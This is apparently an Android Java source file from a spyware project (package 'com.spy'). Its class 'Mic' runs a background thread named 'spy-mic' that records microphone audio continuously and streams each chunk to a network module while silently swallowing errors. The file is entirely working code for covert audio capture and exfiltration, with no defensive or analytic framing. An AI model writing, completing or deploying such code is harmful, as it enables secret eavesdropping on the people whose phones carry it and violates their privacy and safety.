package com.spy;

import android.content.Context;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;

public final class Mic {

    private static volatile boolean on;
    private static AudioRecord rec;
    private static Thread worker;

    private Mic() {}

    static boolean on() { return on; }

    static void start(Context c) {
        if (on) return;
        on = true;
        Net.promoteMic();
        final int hz = Config.MIC_HZ;
        final int chunk = Math.max(320, hz * Config.MIC_CHUNK_MS / 1000) * 2;
        worker = new Thread(() -> {
            try {
                int min = AudioRecord.getMinBufferSize(hz,
                        AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT);
                rec = new AudioRecord(MediaRecorder.AudioSource.MIC, hz,
                        AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT,
                        Math.max(min, chunk * 4));
                rec.startRecording();
                byte[] buf = new byte[chunk];
                while (on) {
                    int n = rec.read(buf, 0, buf.length);
                    if (n > 0) {
                        byte[] part = new byte[n];
                        System.arraycopy(buf, 0, part, 0, n);
                        Net.fast(Net.AUDIO, part);
                    }
                }
            } catch (Exception ignored) {
            } finally {
                release();
                Net.refresh();
            }
        }, "spy-mic");
        worker.start();
    }

    private static void release() {
        try { if (rec != null) rec.stop(); } catch (Exception ignored) {}
        try { if (rec != null) rec.release(); } catch (Exception ignored) {}
        rec = null;
    }

    static void stop() {
        on = false;
        release();
        Net.refresh();
    }
}